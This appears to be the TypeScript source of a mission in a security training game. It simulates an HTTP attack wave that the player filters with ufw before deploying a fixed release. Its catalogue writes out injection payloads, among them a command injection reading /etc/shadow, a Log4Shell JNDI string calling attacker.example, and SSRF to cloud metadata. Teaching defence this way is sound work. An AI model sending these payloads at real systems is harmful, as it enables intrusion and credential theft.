// Blueprint 09 §6 (reescrito 2026-10-19): Misión 01 · Firewall, jugada dentro del juego contra srv-01.
// Una oleada de peticiones HTTP (clientes legítimos + inyecciones desde IPs de documentación) golpea
// nginx. El jugador la lee en el access.log, filtra en el borde con ufw sin tumbar a los legítimos, y
// despliega la versión que valida la entrada (la corrección vive en el código). Motor PURO: monta el
// escenario (semilla, G5), define objetivos y los comprueba leyendo la simulación (ufw, release, salud).
import { rngNext } from '../../../core/rng'
import type { L10n } from '../../../core/types'
import type { HubSnapshot } from '../../state/types'
import { probe } from '../../server/engine'
import { releaseOf } from '../../server/sim/catalog'
import { ufwVerdict } from '../../server/sim/ufw'
import { isServing } from '../../server/sim/units'
import type { SimAction, HttpRequestSpec } from '../../server/sim/types'
import type { MissionCheckContext, MissionEngine, MissionProgress, ObjectiveStatus } from '../types'

/** Una clase de inyección del catálogo (09 §1.3). */
interface AttackClass {
  readonly id: string
  readonly name: L10n
  /** La petición tal como aparece en el access.log (código, no se traduce). */
  readonly request: string
  /** Ruta HTTP para montar la petición (GET, no tumba el proceso). */
  readonly path: string
  /** Cómo se previene en el código. */
  readonly fix: L10n
}

// Catálogo de clases (variantes codificadas incluidas). Todas GET para el montaje (no crashean v1.4.2:
// la caída del proceso la causaría un POST malformado, que NO montamos para no cobrarle al jugador la
// penalización de caída del hub; la lección «valida la entrada» se cumple desplegando v1.4.3).
const CLASSES: readonly AttackClass[] = [
  {
    id: 'sqli',
    name: { es: 'inyección SQL', en: 'SQL injection' },
    request: "GET /api/rooms?id=1' OR '1'='1",
    path: "/api/rooms?id=1'%20OR%20'1'='1",
    fix: {
      es: 'consultas parametrizadas; el dato nunca se concatena en el SQL.',
      en: 'parameterized queries; data is never concatenated into SQL.',
    },
  },
  {
    id: 'xss',
    name: { es: 'XSS', en: 'XSS' },
    request: 'GET /api/rooms?q=<script>alert(1)</script>',
    path: '/api/rooms?q=%3Cscript%3Ealert(1)%3C/script%3E',
    fix: {
      es: 'escape de salida al renderizar; nunca HTML sin escapar.',
      en: 'output escaping on render; never unescaped HTML.',
    },
  },
  {
    id: 'traversal',
    name: { es: 'path traversal', en: 'path traversal' },
    request: 'GET /static/..%2f..%2f.env',
    path: '/static/..%2f..%2f.env',
    fix: {
      es: 'resolver y validar la ruta dentro de un directorio permitido.',
      en: 'resolve and confine the path to an allowed directory.',
    },
  },
  {
    id: 'cmdi',
    name: { es: 'inyección de comandos', en: 'command injection' },
    request: 'GET /api/ping?ip=192.0.2.10;cat /etc/shadow',
    path: '/api/ping?ip=192.0.2.10;cat%20/etc/shadow',
    fix: {
      es: 'no pasar la entrada a una shell; usar APIs con argumentos.',
      en: 'never pass input to a shell; use argument APIs.',
    },
  },
  {
    id: 'ssti',
    name: { es: 'SSTI', en: 'SSTI' },
    request: 'GET /api/hello?n={{7*7}}',
    path: '/api/hello?n=%7B%7B7*7%7D%7D',
    fix: {
      es: 'no interpolar la entrada en plantillas del servidor.',
      en: 'never interpolate input into server templates.',
    },
  },
  {
    id: 'log4shell',
    name: { es: 'Log4Shell', en: 'Log4Shell' },
    request: 'GET /api/rooms (User-Agent: ${jndi:ldap://attacker.example/a})',
    path: '/api/rooms?ua=%24%7Bjndi:ldap://attacker.example/a%7D',
    fix: { es: 'librería de logging parcheada; sin búsqueda JNDI.', en: 'patched logging library; no JNDI lookups.' },
  },
  {
    id: 'ssrf',
    name: { es: 'SSRF', en: 'SSRF' },
    request: 'GET /api/preview?url=http://169.254.169.254',
    path: '/api/preview?url=http://169.254.169.254',
    fix: {
      es: 'lista de destinos permitidos; bloquear IPs internas.',
      en: 'allowlist of destinations; block internal IPs.',
    },
  },
  {
    id: 'nosqli',
    name: { es: 'NoSQL injection', en: 'NoSQL injection' },
    request: 'GET /api/login?pass[$ne]=null',
    path: '/api/login?pass%5B$ne%5D=null',
    fix: {
      es: 'validar tipos; nunca pasar objetos del cliente al query.',
      en: 'validate types; never pass client objects to the query.',
    },
  },
  {
    id: 'proto',
    name: { es: 'prototype pollution', en: 'prototype pollution' },
    request: 'GET /api/profile?__proto__[admin]=1',
    path: '/api/profile?__proto__%5Badmin%5D=1',
    fix: {
      es: 'rechazar claves __proto__/constructor al fusionar.',
      en: 'reject __proto__/constructor keys on merge.',
    },
  },
  {
    id: 'jwt-none',
    name: { es: 'JWT alg: none', en: 'JWT alg: none' },
    request: 'GET /api/me (Authorization: Bearer eyJhbGciOiJub25lIn0.eyJzdWIiOiIxIn0.)',
    path: '/api/me?token=eyJhbGciOiJub25lIn0.eyJzdWIiOiIxIn0.',
    fix: {
      es: 'exigir y verificar el algoritmo; rechazar alg: none.',
      en: 'require and verify the algorithm; reject alg: none.',
    },
  },
]

export interface WaveItem {
  readonly ip: string
  readonly request: string
  readonly path: string
  readonly classId: string
  readonly className: L10n
  readonly fix: L10n
}

export interface LegitItem {
  readonly ip: string
  readonly request: string
  /** Ruta HTTP para montar la petición. */
  readonly path: string
}

export interface FirewallScenario {
  readonly attackers: readonly WaveItem[]
  readonly legit: readonly LegitItem[]
}

/** IPs de documentación (RFC 5737) para los atacantes, deterministas por posición. */
function attackerIp(n: number): string {
  return n % 2 === 0 ? `198.51.100.${String(66 + n)}` : `203.0.113.${String(200 + n)}`
}

/** Clientes estables (legítimos): siempre las mismas IPs, para que bloquearlas sea un falso positivo. */
const LEGIT: readonly LegitItem[] = [
  { ip: '203.0.113.10', request: 'GET /api/rooms', path: '/api/rooms' },
  { ip: '203.0.113.11', request: 'GET /api/health', path: '/api/health' },
  { ip: '203.0.113.12', request: "GET /api/rooms?q=O'Higgins", path: "/api/rooms?q=O'Higgins" },
]

const WAVE_SIZE = 6

/** Baraja determinista (Fisher-Yates con el RNG de semilla). */
function shuffle<T>(items: readonly T[], seed: number): { items: T[]; rng: number } {
  const out = [...items]
  let rng = seed | 0
  for (let i = out.length - 1; i > 0; i -= 1) {
    const [value, next] = rngNext(rng)
    rng = next
    const j = Math.floor(value * (i + 1))
    const a = out[i] as T
    out[i] = out[j] as T
    out[j] = a
  }
  return { items: out, rng }
}

/** Construye el escenario (determinista por semilla): atacantes y legítimos de la oleada. */
export function buildFirewallScenario(seed: number): FirewallScenario {
  const { items } = shuffle(CLASSES, seed)
  const attackers: WaveItem[] = items.slice(0, WAVE_SIZE).map((cls, i) => ({
    ip: attackerIp(i),
    request: cls.request,
    path: cls.path,
    classId: cls.id,
    className: cls.name,
    fix: cls.fix,
  }))
  return { attackers, legit: LEGIT }
}

const OBJECTIVES = [
  {
    id: 'edge',
    required: true,
    points: 40,
    label: {
      es: 'Bloquea la oleada en el borde (ufw deny from …)',
      en: 'Block the wave at the edge (ufw deny from …)',
    },
    detail: {
      es: 'Lee el access.log (tail -f / grep), ubica las IPs que inyectan y niégalas: sudo ufw deny from <ip>.',
      en: 'Read the access.log (tail -f / grep), find the injecting IPs and deny them: sudo ufw deny from <ip>.',
    },
    hint: {
      es: "cat /var/log/nginx/access.log | awk '{print $1}' | sort | uniq -c | sort -rn muestra quién manda más.",
      en: "cat /var/log/nginx/access.log | awk '{print $1}' | sort | uniq -c | sort -rn shows who sends the most.",
    },
  },
  {
    id: 'no-fp',
    required: true,
    points: 20,
    label: {
      es: 'No bloquees tráfico legítimo (sin falsos positivos)',
      en: 'Do not block legitimate traffic (no false positives)',
    },
    detail: {
      es: 'Un apóstrofo en un apellido es un dato válido: bloquear a un cliente real también rompe el servicio.',
      en: 'An apostrophe in a surname is valid data: blocking a real client also breaks the service.',
    },
  },
  {
    id: 'fix',
    required: true,
    points: 40,
    label: {
      es: 'Despliega la corrección en el código (valida la entrada)',
      en: 'Deploy the fix in the code (validates input)',
    },
    detail: {
      es: 'Desde el PC: scp ~/builds/reservas-api-v1.4.3.tar.gz ops@10.0.9.10:/srv/releases/. Luego, en srv-01: sudo ops-deploy v1.4.3 (sin punto final).',
      en: 'From the PC: scp ~/builds/reservas-api-v1.4.3.tar.gz ops@10.0.9.10:/srv/releases/. Then, on srv-01: sudo ops-deploy v1.4.3 (no trailing period).',
    },
  },
] as const

export const firewallEngine: MissionEngine = {
  id: 'firewall',
  reward: 100,
  briefing: {
    situation: [
      {
        es: 'Son las 23:47. Una oleada de peticiones HTTP golpea a srv-01 por nginx: mezcla clientes reales con intentos de inyección desde internet.',
        en: 'It is 23:47. A wave of HTTP requests is hitting srv-01 through nginx: it mixes real clients with injection attempts from the internet.',
      },
      {
        es: 'Léela en el access.log, filtra en el borde con ufw sin tumbar a los legítimos y despliega la versión que valida la entrada.',
        en: 'Read it in the access.log, filter at the edge with ufw without taking down the legit clients, and deploy the version that validates input.',
      },
    ],
    simulated: {
      es: 'Todo es simulado: la oleada, las IPs (rangos de documentación) y srv-01. Nada se ejecuta de verdad.',
      en: 'Everything is simulated: the wave, the IPs (documentation ranges) and srv-01. Nothing really runs.',
    },
  },
  objectives: OBJECTIVES.map((o) => ({ ...o })),
  debrief: {
    what: [
      {
        es: 'La oleada traía SQLi, XSS, path traversal, inyección de comandos, SSTI, Log4Shell, SSRF, NoSQLi, prototype pollution y JWT alg: none, con variantes codificadas.',
        en: 'The wave carried SQLi, XSS, path traversal, command injection, SSTI, Log4Shell, SSRF, NoSQLi, prototype pollution and JWT alg: none, with encoded variants.',
      },
      {
        es: 'El apóstrofo de O’Higgins es un dato válido: bloquearlo habría sido un falso positivo que también tira el servicio.',
        en: 'The apostrophe in O’Higgins is valid data: blocking it would have been a false positive that also takes the service down.',
      },
    ],
    idea: {
      es: 'Un filtro en el borde compra tiempo. La corrección vive en el código.',
      en: 'A filter at the edge buys time. The fix lives in the code.',
    },
    transition: {
      es: 'El firewall filtra lo que entra por HTTP. No todo entra por ahí.',
      en: 'The firewall filters what comes in over HTTP. Not everything does.',
    },
  },
  exits: [
    // De dónde sale la misión (apps/copy.ts, missionOrigins): el análisis contra el OWASP Top 10 del
    // pilar de seguridad. Antes llevaba a /work, que todavía no muestra ese caso (D7).
    {
      route: 'about',
      hash: 'pillar-security',
      label: { es: 'Seguridad: el análisis contra el OWASP Top 10', en: 'Security: the OWASP Top 10 assessment' },
      note: {
        es: 'En el juego filtraste en el borde. Aquí, el análisis real del que sale esta misión.',
        en: 'In the game you filtered at the edge. Here is the real assessment this mission comes from.',
      },
    },
  ],
  stage(seed): readonly SimAction[] {
    const scenario = buildFirewallScenario(seed)
    const actions: SimAction[] = []
    // Montaje: la oleada queda en el access.log de nginx con la IP de origen real de cada cliente
    // (`clientIp`): la que el jugador tiene que negar con ufw. Peticiones GET (no tumban el proceso).
    for (const item of [...scenario.legit, ...scenario.attackers]) {
      const request: HttpRequestSpec = {
        method: 'GET',
        url: `http://127.0.0.1${item.path}`,
        headers: [],
        body: null,
        maxTime: null,
      }
      actions.push({ type: 'http', from: 'srv-01', request, ua: 'browser/1.0 (wave; simulated)', clientIp: item.ip })
    }
    return actions
  },
  check({ snapshot, run }: MissionCheckContext): MissionProgress {
    return checkFirewall(snapshot, buildFirewallScenario(run.seed))
  },
}

/** Comprobación pura, separada para poder pasar el escenario por semilla desde el contexto. */
export function checkFirewall(snapshot: HubSnapshot, scenario: FirewallScenario): MissionProgress {
  const ufw = snapshot.sim.ufw
  const api = snapshot.sim.units.api
  const total = scenario.attackers.length
  const blocked = scenario.attackers.filter((a) => ufwVerdict(ufw, a.ip, 80) !== 'allow').length
  const deniedLegit = scenario.legit.filter((l) => ufwVerdict(ufw, l.ip, 80) === 'deny').length
  const release = releaseOf(snapshot.sim.release)
  const fixed = release?.validates === true && isServing(api) && probe(snapshot.sim) !== 'error'

  const edgePts = total === 0 ? 40 : Math.round((40 * blocked) / total)
  const fpPts = Math.max(0, 20 - 10 * deniedLegit)
  const fixPts = fixed ? 40 : 0

  const statuses: ObjectiveStatus[] = [
    { id: 'edge', done: blocked === total && total > 0, points: edgePts },
    { id: 'no-fp', done: deniedLegit === 0, points: fpPts },
    { id: 'fix', done: fixed, points: fixPts },
  ]
  const def = (id: string) => OBJECTIVES.find((o) => o.id === id)
  const breakdown = statuses.map((s) => ({
    id: s.id,
    label: def(s.id)?.label ?? { es: s.id, en: s.id },
    points: s.points,
  }))
  const points = statuses.reduce((sum, s) => sum + s.points, 0)
  const complete = statuses.every((s) => s.done)
  return { statuses, breakdown, points, complete }
}
